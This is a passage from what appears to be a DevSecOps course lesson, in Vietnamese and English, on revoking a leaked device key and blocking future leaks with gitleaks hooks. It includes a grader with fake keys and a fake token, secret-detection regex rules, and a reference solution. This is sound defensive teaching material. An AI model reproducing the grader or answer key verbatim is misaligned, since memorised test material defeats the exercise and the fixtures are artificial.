check('K07', 'chỉ ra đúng nguồn lạ trong nhật ký', (s) =&gt; { respond(s.lab); return sameSet(report(s.lab).unknownSources, ['198.51.100.77']); });
check('K08', 'chạy lại không cấp thêm khoá', (s) =&gt; {
  respond(s.lab);
  const before = provider(s.lab).events().length;
  const r = respond(s.lab);
  return before === 2 &amp;&amp; r.status === 0 &amp;&amp; provider(s.lab).events().length === 2;
});
check('K09', 'thu hồi hỏng: thoát khác 0, chưa đụng gì', (s) =&gt; {
  const text = read(path.join(s.repo, '.env'));
  const r = respond(s.lab, { LAB_FAIL: 'revoke' });
  return r.status !== 0 &amp;&amp; provider(s.lab).events().length === 0 &amp;&amp; read(path.join(s.repo, '.env')) === text;
});
check('K10', 'cấp khoá hỏng giữa chừng: chạy lại thì xong', (s) =&gt; {
  const r1 = respond(s.lab, { LAB_FAIL: 'issue' });
  const r2 = respond(s.lab);
  return r1.status !== 0 &amp;&amp; r2.status === 0 &amp;&amp; provider(s.lab).status(fingerprint(envKey(s.lab))) === 'active';
});
check('K11', 'script ứng cứu không viết lại lịch sử', (s) =&gt; {
  const before = refs(s.repo);
  respond(s.lab);
  return before.every((sha) =&gt; refs(s.repo).some((now) =&gt; sh(s.repo, 'git', ['merge-base', '--is-ancestor', sha, now]).status === 0));
});

// ---- Part B: block the next one ----
const install = (s) =&gt; {
  for (const [name, dir] of [['pre-commit', path.join(s.repo, '.git', 'hooks')], ['pre-receive', path.join(s.server, 'hooks')]]) {
    fs.copyFileSync(path.join(sol, name), path.join(dir, name));
    fs.chmodSync(path.join(dir, name), 0o755);
    fs.copyFileSync(path.join(sol, 'gitleaks.toml'), path.join(dir, 'gitleaks.toml'));
  }
};
const commit = (s, file, text, msg, flags = [], extra) =&gt; {
  write(path.join(s.repo, file), text);
  git(s.repo, 'add', '-A');
  return sh(s.repo, 'git', ['commit', '-qm', msg, ...flags], extra).status === 0;
};
const push = (s, ref = 'main', extra) =&gt; sh(s.repo, 'git', ['push', '-q', 'origin', ref], extra).status === 0;
const code = (key) =&gt; &#96;export const fallback = '&#36;{key}';&#92;n&#96;;
// Skip the local hook with --no-verify, then see whether the server blocks
const rejected = (s, text, msg = 'them tinh nang') =&gt; commit(s, 'src/new.js', text, msg, ['--no-verify']) &amp;&amp; !push(s);

check('K12', 'pre-commit chặn khoá thiết bị mới', (s) =&gt; { install(s); return !commit(s, 'src/new.js', code(newKey()), 'them'); });
check('K13', 'máy chủ chặn dù đã --no-verify', (s) =&gt; { install(s); return rejected(s, code(newKey())); });
check('K14', 'máy chủ chặn khoá nằm trong lời nhắn commit', (s) =&gt; { install(s); return rejected(s, 'ok&#92;n', &#96;thu &#36;{newKey()}&#96;); });
check('K15', 'chú thích gitleaks:allow không mở được cửa máy chủ', (s) =&gt; {
  install(s);
  return rejected(s, &#96;export const fallback = '&#36;{newKey()}'; // gitleaks:allow&#92;n&#96;);
});
check('K16', 'thay đổi sạch (kể cả khoá mẫu toàn số 0) đi qua', (s) =&gt; {
  install(s);
  return commit(s, 'test/fixtures/device.json', &#96;{"id":"lfd_&#36;{'0'.repeat(32)}"}&#92;n&#96;, 'du lieu mau') &amp;&amp; push(s);
});
check('K17', 'quy tắc mặc định vẫn còn', (s) =&gt; {
  install(s);
  const fake = 'gh' + 'p_' + newKey().slice(4) + 'Ab9Z';   // FAKE token assembled at run time
  return rejected(s, &#96;export const token = '&#36;{fake}';&#92;n&#96;);
});
check('K18', 'gitleaks hỏng thì commit và push đều bị chặn', (s) =&gt; {
  install(s);
  const bin = path.join(s.lab, 'bin');
  write(path.join(bin, 'gitleaks'), '#!/bin/sh&#92;nexit 1&#92;n');   // a FAKE gitleaks that always fails
  fs.chmodSync(path.join(bin, 'gitleaks'), 0o755);
  const broken = { PATH: &#96;&#36;{bin}:&#36;{process.env.PATH}&#96; };
  const blocked = !commit(s, 'src/a.js', 'export const a = 1;&#92;n', 'sach', [], broken);
  git(s.repo, 'commit', '-qm', 'sach', '--no-verify', '--allow-empty');
  return blocked &amp;&amp; !push(s, 'main', broken);
});
check('K19', 'máy chủ chặn cả khi đẩy nhánh mới', (s) =&gt; {
  install(s);
  git(s.repo, 'switch', '-q', '-c', 'feat/x');
  return commit(s, 'src/new.js', code(newKey()), 'them', ['--no-verify']) &amp;&amp; !push(s, 'feat/x');
});

check('K20', 'git bên trong gitleaks lỗi thì commit và push đều bị chặn', (s) =&gt; {
  install(s);
  // Make "git diff" and "git log -p" REALLY fail on .js files, in both repositories
  for (const [repo, info] of [[s.repo, path.join(s.repo, '.git', 'info')], [s.server, path.join(s.server, 'info')]]) {
    git(repo, 'config', 'diff.broken.textconv', 'false');
    write(path.join(info, 'attributes'), '*.js diff=broken&#92;n');
  }
  const blocked = !commit(s, 'src/a.js', code(newKey()), 'them');
  git(s.repo, 'commit', '-qm', 'them', '--no-verify', '--allow-empty');
  return blocked &amp;&amp; !push(s);
});

console.log(&#96;KẾT QUẢ: &#36;{passed}/&#36;{total}&#96;);
process.exitCode = passed === total ? 0 : 1;</code></pre>
<pre><code class="language-bash">node 03-cham.mjs khoi-dau</code></pre>
<div class="out">FAIL K01 khoá đã lộ bị từ chối
FAIL K02 khoá mới chạy được, .env giữ dòng khác, quyền 600
FAIL K03 màn hình không in khoá nào
FAIL K04 bằng chứng không chứa khoá nào
FAIL K05 thu hồi là thao tác đầu tiên
FAIL K06 kiểm kê đúng bốn chỗ còn bản sao
FAIL K07 chỉ ra đúng nguồn lạ trong nhật ký
FAIL K08 chạy lại không cấp thêm khoá
FAIL K09 thu hồi hỏng: thoát khác 0, chưa đụng gì
FAIL K10 cấp khoá hỏng giữa chừng: chạy lại thì xong
PASS K11 script ứng cứu không viết lại lịch sử
FAIL K12 pre-commit chặn khoá thiết bị mới
FAIL K13 máy chủ chặn dù đã --no-verify
FAIL K14 máy chủ chặn khoá nằm trong lời nhắn commit
FAIL K15 chú thích gitleaks:allow không mở được cửa máy chủ
PASS K16 thay đổi sạch (kể cả khoá mẫu toàn số 0) đi qua
FAIL K17 quy tắc mặc định vẫn còn
FAIL K18 gitleaks hỏng thì commit và push đều bị chặn
FAIL K19 máy chủ chặn cả khi đẩy nhánh mới
FAIL K20 git bên trong gitleaks lỗi thì commit và push đều bị chặn
KẾT QUẢ: 2/20</div>
<p>Two green cases deserve a look. K11 passes because the starter script only adds a commit and rewrites nothing. K16 passes because this door blocks nothing, so a clean change walks through. A “no false block” case means something only when read together with the “does block” cases.</p>
<div class="callout danger"><p>If this were a real key: <strong>revoke or rotate first</strong>, and clean history afterwards. A removal commit, or even a force push (overwriting history), does not take back copies other people already have. The full playbook is in <a href="/courses/devsecops/learn?lessonSlug=dso-2-5-lo-roi">lesson 2.5</a>.</p></div>
<h3>Hints in three levels</h3>
<p>Stop at the first level that helps. Do part A first, then part B. After each change, run <code>node 03-cham.mjs cua-toi</code>.</p>
<h4>Level 1 — direction</h4>
<ul>
<li>If the power fails right after any line of your script, what must the next run ask the issuer and <code>.env</code> to know where it stands?</li>
<li>You need the key to search for copies. Where can you get it without typing it or pasting it into a command?</li>
<li>For each hook ask: is it scanning <em>what is already there</em> or <em>what is arriving</em>?</li>
</ul>
<h4>Level 2 — tools</h4>
<ul>
<li><code>git show &lt;commit&gt;:&lt;path&gt;</code> reads the file at the commit the alert points to. <code>git rev-list --all</code> lists commits from every ref. <code>git diff-tree</code> says which files a commit changed.</li>
<li>Write <code>.env</code> to a temporary file and <code>fs.renameSync</code> it over, so a half-written file never exists.</li>
<li><code>git help hooks</code>, section <code>pre-receive</code>: each line on stdin (standard input) is <code>old-id new-id ref-name</code>; an all-zero id means the ref is being created or deleted.</li>
<li>Flags worth reading in <code>gitleaks git --help</code> and <code>gitleaks stdin --help</code>: <code>--log-opts</code>, <code>--config</code>, <code>--exit-code</code>, <code>--ignore-gitleaks-allow</code>.</li>
<li>Do not trust the exit code alone: make gitleaks scan a commit range that does not exist, and read both what it prints and <code>$?</code>.</li>
</ul>
<h4>Level 3 — nearly the answer</h4>
<ul>
<li>K08, K10: ask for state before acting. Call <code>revoke</code> only if not yet revoked; call <code>issue</code> only if the key in <code>.env</code> is not <code>active</code>.</li>
<li>K14: <code>gitleaks git</code> does not read commit messages. Pipe <code>git log --format=%B &lt;range&gt;</code> into <code>gitleaks stdin</code>.</li>
<li>K19: for a new ref the range to scan is <code>&lt;new-id&gt; --not --all</code> (commits no ref on the server has yet).</li>
<li>K16: the all-zero sample key has low <strong>entropy</strong> (how “jumbled” a string is); give the rule an <code>entropy</code> threshold.</li>
<li>K20: capture gitleaks’ stderr (error output) together with the rest using <code>2&gt;&amp;1</code>; block when the exit code is non-zero <em>or</em> the log has an <code>ERR</code> line. Do it in both hooks.</li>
</ul>
<h3>Rubric (10 points)</h3>
<p>The grader gives the first eight points; a group scores only when all its cases pass. A classmate grades the last two.</p>
<table><thead><tr><th>Criterion</th><th>Evidence</th><th>Points</th></tr></thead><tbody>
<tr><td>Old key dead, new key alive, revoked first</td><td>K01 K02 K05</td><td>2</td></tr>
<tr><td>No further leak</td><td>K03 K04</td><td>1</td></tr>
<tr><td>Inventory of copies and unknown source</td><td>K06 K07</td><td>2</td></tr>
<tr><td>Rerun and mid-way failure are both safe</td><td>K08 K09 K10 K11</td><td>1</td></tr>
<tr><td>New keys blocked locally and on the server</td><td>K12 K13 K14 K15 K19</td><td>1</td></tr>
<tr><td>No false block, old rules kept, fail closed</td><td>K16 K17 K18 K20</td><td>1</td></tr>
<tr><td>A 10-line report to your mentor: done, unknown, who continues</td><td><code>docs/su-co.md</code></td><td>1</td></tr>
<tr><td>At least three real limits of the door, each with a way to reproduce it</td><td><code>docs/gioi-han.md</code></td><td>1</td></tr>
</tbody></table>
<h3>🚀 Stretch challenges</h3>
<ul>
<li>Add a <em>second</em> leaked key to the scene. Turn the alert into a list and keep the script safe to rerun.</li>
<li>Put the key inside a <code>.tar.gz</code> file in the repo. Predict whether the scanner sees it, then look up <code>--max-archive-depth</code> in <code>gitleaks git --help</code>.</li>
<li>Close the “tag message” limit: in <code>pre-receive</code>, if <code>git cat-file -t</code> of the new id is <code>tag</code>, scan that object’s content too. Write grading case K21.</li>
<li>Add a server-side “bypass with a reason” path as in lesson 2.4: record who, why and until when; store no key.</li>
<li>Write a case proving the response script never puts the key in a child process’s command-line arguments (others on the same machine may be able to see arguments).</li>
</ul>
<h3>🛠 Project milestone 2: your own project’s secrets</h3>
<p>Take the topic you registered in <a href="/courses/devsecops/learn?lessonSlug=dso-0-8-bat-dau-tai-day">lesson 0.8</a> (sample topic: “A secure pipeline for LabFlow”). Milestone 1 wrote the <code>pre-commit</code> and <code>pr</code> stations into your gate map. Now make the secrets part actually run.</p>
<table><thead><tr><th>Topic</th><th>The secret to write a playbook for first</th></tr></thead><tbody>
<tr><td>LabFlow</td><td>IoT device keys and the AI assistant’s API key</td></tr>
<tr><td>Express + Prisma shop API</td><td><code>DATABASE_URL</code> and the login token signing key</td></tr>
<tr><td>SWP391 group project</td><td>The <code>.env</code> file passed around the group</td></tr>
<tr><td>Spring Boot library / clinic booking service</td><td>The database password in <code>application.properties</code></td></tr>
<tr><td>MMA301 mobile app backend</td><td>App signing key and push notification key</td></tr>
<tr><td>Blog on a VPS</td><td>The SSH deploy key</td></tr>
<tr><td>Your own choice</td><td>The secret whose leak would hurt most</td></tr>
</tbody></table>
<p>Submit, inside your own repo:</p>
<ol>
<li><code>security/so-bi-mat.yml</code> (secret register): at least three secrets, each with an owner, possible damage, where to revoke, who consumes it, where the usage log is. Template in lesson 2.5. <strong>No values.</strong></li>
<li><code>.gitleaks.toml</code> with <code>useDefault = true</code> and at least one rule for your project’s own secret shape, plus one case that must be caught and one that must not.</li>
<li><code>.githooks/pre-commit</code> and a CI scanning job following <a href="/courses/devsecops/learn?lessonSlug=dso-2-2-pre-commit">lesson 2.2</a> (<code>ci-scan.sh</code> and <code>secret-scan.yml</code>). If the repo is on GitHub, check the push protection status as in lesson 2.4.<br>Git does <em>not</em> run hooks in <code>.githooks/</code> by itself. Make the file executable, then point Git there; the <code>git config</code> command must be run <strong>once in every clone</strong>, so put it in the README for newcomers:<br><code>chmod +x .githooks/pre-commit</code><br><code>git config core.hooksPath .githooks</code><br>The sample hook in lesson 2.2 judges by exit code; add the <code>ERR</code> line check from the solution below. Also make sure <code>.gitignore</code> covers temporary copies of <code>.env</code> (for example <code>.env*</code> plus <code>!.env.example</code>).</li>
<li><code>evidence/quet-lich-su.txt</code>: one scan of all refs <em>and</em> commit messages of your real repo (command below).</li>
<li><code>docs/su-co-bi-mat.md</code>: a first-hour playbook for your most worrying secret, and one <strong>drill</strong> in a test environment, with the start time and the time the old key was rejected.</li>
</ol>
<pre><code class="language-bash">mkdir -p evidence
git fetch --all --tags
{
  gitleaks git . --redact --verbose --no-banner --no-color 2&gt;&amp;1
  git log --all --format=%B | gitleaks stdin --redact --verbose --no-banner --no-color 2&gt;&amp;1
} &gt; evidence/quet-lich-su.txt
grep -E ' (ERR|FTL) ' evidence/quet-lich-su.txt</code></pre>
<p>“All refs” here means only the refs <em>your clone currently has</em>, hence <code>git fetch --all --tags</code> first. Refs that exist only on the server and that an ordinary fetch does not bring down (for example pull request refs on GitHub) are <strong>not scanned</strong>; say so in the evidence file. The final <code>grep</code> must print nothing: if it prints a line, the scan hit an error and its “no leaks found” cannot be trusted.</p>
<div class="callout warn"><p>Verbose gitleaks output includes author names and email addresses. Remove them before committing the evidence file. If you find a real secret, stop the milestone and revoke it first.</p></div>
<p><strong>Done when:</strong> in a clone where you have run <code>git config core.hooksPath .githooks</code>, a bait with your key’s shape committed on a throwaway branch is blocked by the hook; the same bait committed with <code>--no-verify</code> turns CI red; the register has no empty cell in the “where to revoke” column; and you can tell in one minute who does what, in which order, if this key leaks.</p>
<h3>How it is done at a company</h3>
<p>In your first week as a DevOps intern you are unlikely to be asked to rotate a production key (the environment real users use). It is more likely that you are <em>the one who leaked it</em>, or the first to notice. The right move is to tell the owner at once through the team’s channel, say which key and where, paste no value, and not force push on your own.</p>
<table><thead><tr><th>Habits you may meet (every team differs)</th><th>What an intern can do</th></tr></thead><tbody>
<tr><td>A security champion (the team’s security contact) receives the first alert</td><td>Ask for that person’s name in week one</td></tr>
<tr><td>A runbook (step-by-step instructions) per kind of secret</td><td>Read it, and ask which parts nobody has rehearsed</td></tr>
<tr><td>Push protection or server hooks owned by the platform team</td><td>When blocked, fix the commit instead of dodging</td></tr>
<tr><td>Exceptions with a reason, an approver and an expiry</td><td>Do not add <code>gitleaks:allow</code> on your own</td></tr>
<tr><td>Short-lived secrets through OIDC (CI obtains a temporary pass with its own identity instead of storing a long-lived key)</td><td>Read <a href="/courses/github-actions/learn?lessonSlug=ga-6-3-oidc">GitHub Actions 6.3</a></td></tr>
<tr><td>A client asks for compliance evidence</td><td>Keep incident records and scan results, values masked</td></tr>
</tbody></table>
<p>Outsourcing projects often add the client’s own requirement list, for example a deadline for reporting incidents. The contract sets that deadline: ask, do not guess.</p>
<p>On github.com you cannot install your own <code>pre-receive</code> hook; there the server-side door is GitHub’s push protection. A <code>pre-receive</code> hook is usable when the team runs its own Git server (for example GitHub Enterprise Server or self-managed GitLab, in the way each product allows). The idea is the same: the door sits where the pusher cannot edit it.</p>
<h3>cuongthai.com: how much is enough</h3>
<p>cuongthai.com keeps its secrets in a <code>.env</code> file on the VPS, deploys with <code>deploy-nha.sh</code>, and GitHub Actions currently runs only lint/typecheck (style and type checks). One real episode is worth remembering: on 10/10/2026 (10 October), running tests on a personal machine with the real R2 key left test junk in the production bucket, and 98 files had to be cleaned by hand. It was not a key leak, but the lesson is the same: a real key sitting where it is not needed will sooner or later be used by mistake. The fix was a storage and email “sandbox” whenever the process is not production.</p>
<p>For one person and one VPS, what is usually worth doing: a one-page secret register, a <code>pre-commit</code> hook, push protection if the plan and repo allow it, and rehearsing one key rotation once. A central secret vault or automatic rotation is not needed yet. When several people hold access, several machines share a key, or a client asks for audit logs, automation starts to pay off.</p>
<h3>What interviewers ask</h3>
<p><strong>1. (Intern/fresher) “You committed an API key and pushed it. What do you do, in order?”</strong><br>Sample: Tell the owner; revoke the key at the issuer; issue a new one and reload the application; read the usage log; only then clean history and add a blocking rule. <em>Follow-up: why not clean history first?</em> Copies already exist in clones, forks and logs; cleaning does not invalidate the key and costs time. <em>Common mistake:</em> “I delete the file and commit again.”</p>
<p><strong>2. (Intern/fresher) “We have a pre-commit hook. Why also scan on the server or in CI?”</strong><br>Sample: A local hook can be skipped with <code>--no-verify</code>, a fresh clone may not have it installed, and web edits never pass through it. <em>Follow-up: how do CI and pre-receive differ?</em> With <code>pre-receive</code>, the key <em>has already been transmitted to the server</em> but is not accepted into the repository (nobody can fetch it through a ref); your local commit still has to be fixed, and whether to rotate depends on who can read the data or logs on the server side. CI runs after the commit is already in the repository, where anyone with read access can get it, so a real key must be revoked. <em>Common mistake:</em> treating a red CI run as “the leak was prevented”.</p>
<p><strong>3. (1–2 years) “You write an auto-rotation script. How is it safe if it dies halfway?”</strong><br>Sample: Every step reads the state before acting; configuration is written with an atomic rename; on error it exits non-zero and says how far it got; it prints no values. <em>Follow-up: what if issuing succeeds but writing the file fails?</em> A live key nobody uses remains: the next run issues another, so orphan keys must be listed and revoked. <em>Common mistake:</em> “wrap it in try/catch and ignore the error”.</p>
<p><strong>4. (3+ years) “How do you know whether a leaked key was used?”</strong><br>Sample: Filter the issuer’s log by key id from the moment of exposure, and compare sources, times and operations with what you know. <em>Follow-up: nothing looks odd — what do you conclude?</em> Only “nothing seen in the log we still keep”; an attacker may call from your own machine or outside the retention period. <em>Common mistake:</em> “saw nothing, so nothing happened”.</p>
<h3>✅ Reference solution (read after you finish)</h3>
<p>This is one way through the twenty cases, not the only one. <code>loi-giai/ung-cuu.mjs</code>:</p>
<pre><code class="language-javascript">// REFERENCE response: revoke → issue → read the log → test → inventory → record.
// Usage: node ung-cuu.mjs &lt;lab-folder&gt;   (safe to run any number of times)
import fs from 'node:fs';
import path from 'node:path';
import { execFileSync } from 'node:child_process';
import { provider, fingerprint } from '../nha-cung-cap.mjs';

const lab = path.resolve(process.argv[2]);
const repo = path.join(lab, 'labflow');
const envFile = path.join(repo, '.env');
const git = (...a) =&gt; execFileSync('git', ['-C', repo, ...a], { encoding: 'utf8' });
const alert = JSON.parse(fs.readFileSync(path.join(lab, 'canh-bao.json'), 'utf8'));
const api = provider(lab);
const step = (text) =&gt; console.log(&#96;&#36;{new Date().toISOString().slice(11, 19)}  &#36;{text}&#96;);

// 0. Get the leaked key from where the alert points. Keep it in memory; only the fingerprint goes out
const leaked = git('show', &#96;&#36;{alert.commit}:&#36;{alert.path}&#96;).match(/lfd_[0-9a-f]{32}/)?.[0];
if (!leaked) throw new Error('không thấy khoá ở chỗ cảnh báo chỉ');
const fp = fingerprint(leaked);

// 1. REVOKE first. A failure throws and the script stops right here
const already = api.status(fp) === 'revoked';
if (!already) api.revoke(fp);
step(&#96;khoá &#36;{fp}: &#36;{already ? 'đã thu hồi từ trước' : 'vừa thu hồi'}&#96;);

// 2. Issue a new key only if .env does not already hold a live one
const text = fs.readFileSync(envFile, 'utf8');
const current = text.match(/^DEVICE_INGEST_KEY=(.*)$/m)[1];
if (api.status(fingerprint(current)) !== 'active') {
  const fresh = api.issue();
  const tmp = &#96;&#36;{envFile}.tmp&#96;;
  try {
    fs.writeFileSync(tmp, text.replace(/^DEVICE_INGEST_KEY=.*$/m, () =&gt; &#96;DEVICE_INGEST_KEY=&#36;{fresh}&#96;), { mode: 0o600 });
    fs.renameSync(tmp, envFile);          // rename: .env is never half written
  } finally {
    fs.rmSync(tmp, { force: true });      // on error, leave no temp file holding the new key
  }
  step(&#96;đã cấp khoá mới &#36;{fingerprint(fresh)}, ghi vào .env&#96;);
}

// 3. Read the log BEFORE testing, so our own calls do not mix in
const unknownSources = [...new Set(api.log()
  .filter((e) =&gt; e.fp === fp &amp;&amp; e.code === 200 &amp;&amp; !alert.knownSources.includes(e.ip))
  .map((e) =&gt; e.ip))];

// 4. Test: old must be 401, new must be 200
const mine = alert.knownSources[0];
const now = fs.readFileSync(envFile, 'utf8').match(/^DEVICE_INGEST_KEY=(.*)$/m)[1];
const [oldCode, newCode] = [api.call(leaked, mine), api.call(now, mine)];
step(&#96;thử: khoá cũ &#36;{oldCode}, khoá mới &#36;{newCode}&#96;);
if (oldCode !== 401 || newCode !== 200) throw new Error('CHƯA khống chế được');

// 5. Inventory: every commit (messages included) and every file on disk
const places = new Set();
for (const sha of git('rev-list', '--all').trim().split('&#92;n')) {
  if (git('log', '-1', '--format=%B', sha).includes(leaked)) places.add(&#96;message:&#36;{sha.slice(0, 7)}&#96;);
  const files = git('diff-tree', '--root', '-r', '--no-commit-id', '--name-only', '--diff-filter=AMR', sha);
  for (const f of files.split('&#92;n').filter(Boolean)) {
    if (git('show', &#96;&#36;{sha}:&#36;{f}&#96;).includes(leaked)) places.add(&#96;history:&#36;{f}&#96;);
  }
}
for (const rel of fs.readdirSync(lab, { recursive: true })) {
  const parts = rel.split(path.sep);
  if (parts.includes('.git') || parts[0] === 'server.git') continue;   // already covered by the history pass
  const file = path.join(lab, rel);
  if (fs.statSync(file).isFile() &amp;&amp; fs.readFileSync(file, 'utf8').includes(leaked)) places.add(&#96;disk:&#36;{parts.join('/')}&#96;);
}

// 6. Incident record: fingerprint yes, key no
const revoked = api.events().find((e) =&gt; e.type === 'revoke' &amp;&amp; e.fp === fp);
fs.mkdirSync(path.join(lab, 'evidence'), { recursive: true });
fs.writeFileSync(path.join(lab, 'evidence', 'su-co.json'), JSON.stringify({
  secret: alert.secret, fingerprint: fp, revokedAt: revoked.at,
  places: [...places].sort(), unknownSources,
  notDone: ['dọn lịch sử (sau khi báo cả nhóm)', 'xoá log CI cũ', 'xem dữ liệu nguồn lạ đã gửi hoặc đọc'],
}, null, 2) + '&#92;n');
step(&#96;hồ sơ: evidence/su-co.json (&#36;{places.size} chỗ còn bản sao, &#36;{unknownSources.length} nguồn lạ)&#96;);</code></pre>
<ul>
<li>The key is read from the commit the alert points to and stays in memory only.</li>
<li>If <code>revoke</code> fails it throws, the script stops, and <code>.env</code> is untouched.</li>
<li>The log is read before the script makes its own test calls, and familiar addresses are removed.</li>
<li>The temporary file <code>.env.tmp</code> holds the new key. If writing or renaming fails, <code>finally</code> deletes it. If the process is killed outright (power cut, <code>kill -9</code>) no line gets to run, so the lab’s <code>.gitignore</code> lists <code>.env*</code> to keep <code>git add -A</code> from picking it up. Do the same in a real project, adding <code>!.env.example</code> if you commit a sample file.</li>
<li><code>notDone</code> states plainly what was not done. An honest record matters more than a tidy one.</li>
</ul>
<p><code>loi-giai/gitleaks.toml</code>:</p>
<pre><code class="language-text">title = "LabFlow secret rules"

[extend]
useDefault = true

[[rules]]
id = "labflow-device-key"
description = "LabFlow device ingest key"
regex = '''&#92;b(lfd_[0-9a-f]{32})&#92;b'''
secretGroup = 1
# the all-zero sample key has low entropy, so it does not count
entropy = 2.5
keywords = ["lfd_"]</code></pre>
<p><code>loi-giai/pre-commit</code>:</p>
<pre><code class="language-bash">#!/usr/bin/env bash
# .git/hooks/pre-commit — scans what is git add-ed; a broken scanner blocks too
set -u
here=$(cd "$(dirname "$0")" &amp;&amp; pwd)
log=$(gitleaks git --pre-commit --staged --config "$here/gitleaks.toml" &#92;
  --redact --verbose --no-banner --no-color --log-level warn --exit-code 7 2&gt;&amp;1)
status=$?
[[ -z $log ]] || printf '%s&#92;n' "$log" &gt;&amp;2
# gitleaks 8.30.1 can exit 0 although the git inside it failed, so read the ERR lines too
if [[ $status != 0 || $log == *" ERR "* ]]; then
  echo "pre-commit: blocked (secret found, or the scanner failed)" &gt;&amp;2
  exit 1
fi</code></pre>
<p><code>loi-giai/pre-receive</code>:</p>
<pre><code class="language-bash">#!/usr/bin/env bash
# hooks/pre-receive on the server — scans EXACTLY what is being pushed, with the server's config
set -uo pipefail
here=$(cd "$(dirname "$0")" &amp;&amp; pwd)
opts=(--config "$here/gitleaks.toml" --gitleaks-ignore-path "$here" --ignore-gitleaks-allow
  --redact --no-banner --no-color --log-level warn --exit-code 7)

reject() {
  echo "pre-receive: REJECTED - $1" &gt;&amp;2
  exit 1
}

# gitleaks 8.30.1 can exit 0 although the git inside it failed, so read the ERR lines too
scan() {
  local log status
  log=$(gitleaks "$@" "&#36;{opts[@]}" 2&gt;&amp;1)
  status=$?
  [[ -z $log ]] || printf '%s&#92;n' "$log" &gt;&amp;2
  [[ $status == 0 &amp;&amp; $log != *" ERR "* ]]
}

while read -r old new ref; do
  [[ $new =~ ^0+$ ]] &amp;&amp; continue # ref deletion: nothing new to scan
  if [[ $old =~ ^0+$ ]]; then range=("$new" --not --all); else range=("$old..$new"); fi
  # 1) content of each new commit
  scan git . --log-opts="--diff-merges=first-parent &#36;{range[*]}" ||
    reject "secret or scanner error in $ref"
  # 2) commit messages: gitleaks git does not read them
  git log --format=%B "&#36;{range[@]}" | scan stdin ||
    reject "secret or scanner error in commit messages of $ref"
done</code></pre>
<p>The server’s configuration and hook live in <code>server.git/hooks/</code>, where a pusher cannot change them with a push. There are two scans because there are two kinds of content: file changes and commit messages.</p>
<div class="pitfall co-tieu-de"><p><strong>Trap — “gitleaks exited 0, so it scanned and found nothing”.</strong> With gitleaks 8.30.1, when the <code>git</code> command inside it fails, it prints an <code>ERR</code> line, scans 0 commits, says “no leaks found” and <em>still exits 0</em>, even with <code>--exit-code 7</code>. A hook that judges by exit code alone opens the door. Try it on the lab scene:</p></div>
<div class="out">$ gitleaks git tmp/dso26-lab/labflow --log-opts="0000000000000000000000000000000000000001..HEAD" --no-banner --no-color --exit-code 7; echo "exit=$?"
9:15PM ERR [git] fatal: Invalid revision range 0000000000000000000000000000000000000001..HEAD
9:15PM INF Unknown SCM platform. Use --platform to include links in findings. host=
9:15PM ERR error="stderr is not empty"
9:15PM INF 0 commits scanned.
9:15PM INF scanned ~0 bytes (0) in 45.5ms
9:15PM INF no leaks found
exit=0</div>
<div class="lz-flow"><div class="lz-step"><span class="lz-k">Inside</span><span class="lz-t">git fails</span><span class="lz-d">gitleaks gets nothing to scan.</span></div><div class="lz-step"><span class="lz-k">gitleaks</span><span class="lz-t">prints ERR, exits 0</span><span class="lz-d">By exit code it looks exactly like “clean”.</span></div><div class="lz-step"><span class="lz-k">Hook</span><span class="lz-t">reads the log too</span><span class="lz-d">An <code>ERR</code> line means block.</span></div></div>
<p>That is why both <code>pre-commit</code> and <code>pre-receive</code> above block when the exit code is non-zero <strong>or</strong> the log has an <code>ERR</code> line. K18 does <em>not</em> cover this failure, because its fake gitleaks exits 1. K20 covers it by making <code>git diff</code> and <code>git log -p</code> really fail. What remains limited: K20 produces only one kind of error; the check relies on how gitleaks 8.30.1 writes its log, so rerun the grader after upgrading; and a git warning that gitleaks logs as <code>ERR</code> will also make the hook block. Another option for <code>pre-receive</code> is to run git yourself before scanning: <code>git log -p -U0 --diff-merges=first-parent "&#36;{range[@]}" &gt;/dev/null || reject "git failed"</code>; it catches only errors that this separate command also hits.</p>
<pre><code class="language-bash">node 03-cham.mjs loi-giai</code></pre>
<div class="out">PASS K01 khoá đã lộ bị từ chối
PASS K02 khoá mới chạy được, .env giữ dòng khác, quyền 600
PASS K03 màn hình không in khoá nào
PASS K04 bằng chứng không chứa khoá nào
PASS K05 thu hồi là thao tác đầu tiên
PASS K06 kiểm kê đúng bốn chỗ còn bản sao
PASS K07 chỉ ra đúng nguồn lạ trong nhật ký
PASS K08 chạy lại không cấp thêm khoá
PASS K09 thu hồi hỏng: thoát khác 0, chưa đụng gì
PASS K10 cấp khoá hỏng giữa chừng: chạy lại thì xong
PASS K11 script ứng cứu không viết lại lịch sử
PASS K12 pre-commit chặn khoá thiết bị mới
PASS K13 máy chủ chặn dù đã --no-verify
PASS K14 máy chủ chặn khoá nằm trong lời nhắn commit
PASS K15 chú thích gitleaks:allow không mở được cửa máy chủ
PASS K16 thay đổi sạch (kể cả khoá mẫu toàn số 0) đi qua
PASS K17 quy tắc mặc định vẫn còn
PASS K18 gitleaks hỏng thì commit và push đều bị chặn
PASS K19 máy chủ chặn cả khi đẩy nhánh mới
PASS K20 git bên trong gitleaks lỗi thì commit và push đều bị chặn
KẾT QUẢ: 20/20</div>
<p>See what one real response run prints, then run it a second time. <code>05-chay-loi-giai.mjs</code>:</p>
<pre><code class="language-javascript">// Run the solution once on a fresh scene, print the record, then run it again.
import fs from 'node:fs';
import path from 'node:path';
import { buildLab, sh } from './01-dung-lab.mjs';

const { lab } = buildLab('tmp/dso26-lab');
const run = () =&gt; process.stdout.write(sh('.', 'node', ['loi-giai/ung-cuu.mjs', lab]).stdout);
run();
console.log('--- evidence/su-co.json');
process.stdout.write(fs.readFileSync(path.join(lab, 'evidence', 'su-co.json'), 'utf8'));
console.log('--- chạy lại lần hai');
run();</code></pre>
<pre><code class="language-bash">node 05-chay-loi-giai.mjs</code></pre>
<div class="out">14:14:00  khoá 03435d29dcff: vừa thu hồi
14:14:00  đã cấp khoá mới f388674de461, ghi vào .env
14:14:00  thử: khoá cũ 401, khoá mới 200
14:14:00  hồ sơ: evidence/su-co.json (4 chỗ còn bản sao, 1 nguồn lạ)
--- evidence/su-co.json
{
  "secret": "DEVICE_INGEST_KEY",
  "fingerprint": "03435d29dcff",
  "revokedAt": "2026-12-08T14:14:00.864Z",
  "places": [
    "disk:ci-logs/run-42.txt",
    "history:docs/note.md",
    "history:scripts/ping.sh",
    "message:138e760"
  ],
  "unknownSources": [
    "198.51.100.77"
  ],
  "notDone": [
    "dọn lịch sử (sau khi báo cả nhóm)",
    "xoá log CI cũ",
    "xem dữ liệu nguồn lạ đã gửi hoặc đọc"
  ]
}
--- chạy lại lần hai
